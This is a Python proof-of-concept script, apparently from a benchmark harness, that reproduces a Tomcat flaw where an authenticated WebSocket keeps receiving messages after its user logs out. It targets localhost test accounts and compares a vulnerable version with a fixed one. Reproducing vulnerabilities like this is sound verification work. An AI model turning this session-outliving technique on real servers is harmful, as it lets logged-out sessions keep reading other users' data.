#!/usr/bin/env python3
"""Manual reproduction of Apache Tomcat CVE-2026-73180 (WebSocket not closed on session end).

Container-managed BASIC auth, so the WebSocket handshake is authenticated and Tomcat tracks the
socket as an authenticated session (the only path on which it closes the socket when the HTTP
session ends). Lifecycle:
  subject + control authenticate -> each opens a WS (BASIC header + JSESSIONID cookie, so the
  socket is bound to that authenticated HTTP session) -> pre-probe -> the SUBJECT changes its
  session id (post-handshake) and logs out (session invalidated) -> admin publishes a probe
  train -> we watch whether the subject's logged-out socket still receives.

Vulnerable 9.0.120: socket stays open and keeps receiving. Fixed 9.0.121: the container closes
it on session end. Credentials come from REVOBENCH_PW_<USER>; never printed.

    python repro.py --label tomcat:9.0.120
"""

import argparse
import asyncio
import base64
import os
import time

import httpx
from websockets.asyncio.client import connect
from websockets.exceptions import ConnectionClosed

BASE = "http://localhost:8080/app"
WS = "ws://localhost:8080/app/stream"
PROBES = 10
INTERVAL_S = 1.0
TIMEOUT_S = 2.0
NS = 1_000_000_000


def now() -> int:
    return time.perf_counter_ns()


def password_for(user: str) -> str:
    v = os.environ.get("REVOBENCH_PW_" + user.upper())
    if not v:
        raise SystemExit(f"set REVOBENCH_PW_{user.upper()}")
    return v


def basic_header(user: str) -> str:
    raw = f"{user}:{password_for(user)}".encode()
    return "Basic " + base64.b64encode(raw).decode()


class Socket:
    def __init__(self, name: str) -> None:
        self.name = name
        self.ws = None
        self.seen: dict[str, int] = {}
        self.closed = False
        self.closed_t_ns: int | None = None
        self._task: asyncio.Task | None = None

    async def open(self, user: str, jsessionid: str) -> None:
        self.ws = await connect(
            WS, open_timeout=10,
            additional_headers=[("Authorization", basic_header(user)),
                                ("Cookie", f"JSESSIONID={jsessionid}")],
        )
        self._task = asyncio.create_task(self._read())

    async def _read(self) -> None:
        try:
            async for raw in self.ws:
                self.seen[raw if isinstance(raw, str) else raw.decode()] = now()
        except ConnectionClosed:
            pass
        except Exception:
            pass
        finally:
            self.closed = True
            self.closed_t_ns = now()

    async def close(self) -> None:
        if self._task:
            self._task.cancel()
        if self.ws:
            try:
                await self.ws.close()
            except Exception:
                pass


async def wait_seen(sock: Socket, body: str, timeout_s: float) -> bool:
    deadline = now() + int(timeout_s * NS)
    while now() < deadline:
        if body in sock.seen:
            return True
        await asyncio.sleep(0.05)
    return False


async def authed_session(user: str) -> tuple[httpx.AsyncClient, str]:
    """Authenticate `user` via BASIC; return the client (carrying creds+cookie) and JSESSIONID."""
    client = httpx.AsyncClient(base_url=BASE, timeout=10, trust_env=False, auth=(user, password_for(user)))
    r = await client.get("/whoami")
    r.raise_for_status()  # 200 means authenticated and a session cookie was set
    return client, client.cookies["JSESSIONID"]


async def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--label", default="tomcat")
    args = ap.parse_args()

    admin = httpx.AsyncClient(base_url=BASE, timeout=10, trust_env=False)  # /publish is open
    subj = ctrl = None
    ws_subj = Socket("subject")
    ws_ctrl = Socket("control")
    try:
        subj, subj_sid = await authed_session("rahul")
        ctrl, ctrl_sid = await authed_session("anita")
        await ws_subj.open("rahul", subj_sid)
        await ws_ctrl.open("anita", ctrl_sid)
        await asyncio.sleep(0.5)

        (await admin.post("/publish", params={"body": "pre:warmup"})).raise_for_status()
        pre_s = await wait_seen(ws_subj, "pre:warmup", 3)
        pre_c = await wait_seen(ws_ctrl, "pre:warmup", 3)
        print(f"pre-probe  subject={pre_s}  control={pre_c}")
        if not (pre_s and pre_c):
            print("pre-probe failed; aborting")
            return 1

        before = (await subj.get("/whoami")).status_code
        print(f"subject /whoami before = {before} (expect 200)")

        chg = await subj.post("/change-session")
        print(f"change-session -> {chg.status_code}")
        await subj.post("/logout")
        t_ack = now()
        # HTTP read AFTER logout, sent WITHOUT credentials -> the constraint returns 401.
        async with httpx.AsyncClient(base_url=BASE, timeout=10, trust_env=False) as anon:
            after = (await anon.get("/whoami")).status_code
        print(f"subject /whoami after logout (no creds) = {after} (expect 401)")

        rows = []
        for k in range(PROBES):
            target = t_ack + int(k * INTERVAL_S * NS)
            delay = (target - now()) / NS
            if delay > 0:
                await asyncio.sleep(delay)
            body = f"probe:{k}:n{k}"
            subj_open = not ws_subj.closed
            (await admin.post("/publish", params={"body": body})).raise_for_status()
            rows.append((k, (now() - t_ack) / NS, body, subj_open))
        await asyncio.sleep(TIMEOUT_S)

        print(f"\n== {args.label} ==")
        print(f"{'k':>2}  {'t+s':>5}  {'subject_got':>11}  {'control_got':>11}  {'subj_open':>9}")
        leaked = 0
        for k, secs, body, subj_open in rows:
            sg = body in ws_subj.seen
            cg = body in ws_ctrl.seen
            leaked += sg
            print(f"{k:>2}  {secs:>5.1f}  {str(sg):>11}  {str(cg):>11}  {str(subj_open):>9}")
        if ws_subj.closed and ws_subj.closed_t_ns is not None:
            print(f"subject socket closed at t+{(ws_subj.closed_t_ns - t_ack)/NS:.2f}s")
        else:
            print("subject socket still open at end")
        print(f"probes to the logged-out subject socket: {leaked}/{PROBES}")
        print("=> VULNERABLE (socket outlived the session)" if leaked
              else "=> fixed/not-reproduced (socket closed on session end)")
    finally:
        await ws_subj.close(); await ws_ctrl.close()
        await admin.aclose()
        if subj: await subj.aclose()
        if ctrl: await ctrl.aclose()
    return 0


if __name__ == "__main__":
    import sys
    sys.exit(asyncio.run(main()))
